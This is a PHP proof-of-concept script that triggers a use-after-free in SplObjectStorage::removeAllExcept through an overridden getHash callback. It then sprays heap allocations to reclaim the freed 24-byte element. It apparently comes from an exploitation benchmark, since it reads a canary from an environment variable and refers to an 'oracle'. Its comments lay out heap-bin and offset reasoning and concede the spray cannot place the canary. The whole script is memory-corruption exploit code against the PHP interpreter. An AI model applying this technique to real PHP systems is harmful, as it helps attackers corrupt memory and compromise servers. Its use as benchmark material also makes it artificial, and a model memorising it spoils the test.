<?php
error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
$canary = $canary_hex ? hex2bin($canary_hex) : '';

class S extends SplObjectStorage {
    public $other;
    public $spray;

    public function getHash($obj): string {
        if ($this->other) {
            $this->other->offsetUnset($obj);
            $this->other = null;

            // Freed: spl_SplObjectStorageElement (24 bytes, bin #2)
            // Need canary at offset 0 (access_offset=0, access_size=8)
            // zend_reference is exactly 24 bytes → bin #2 reclaim
            // gc.refcount(4) + gc.type_info(4) at offset 0 — not controllable
            // Try SplObjectStorageElement reclaim via attach:
            // offset 0 = obj pointer (not controllable)
            // offset 8 = inf zval (controllable)
            // Neither gives us control at offset 0.
            //
            // Best effort: spray many attach() calls to reclaim the slot.
            // The obj pointer won't match canary, but let's see what the oracle says.
            $dummy_storage = new SplObjectStorage();
            for ($i = 0; $i < 200; $i++) {
                $o = new stdClass();
                $dummy_storage->attach($o);
            }
        }
        return "x";
    }
}

$storage = new SplObjectStorage();
$obj = new stdClass();
$storage->offsetSet($obj);

$filter = new S();
$filter->other = $storage;

$storage->removeAllExcept($filter);
exit(0);
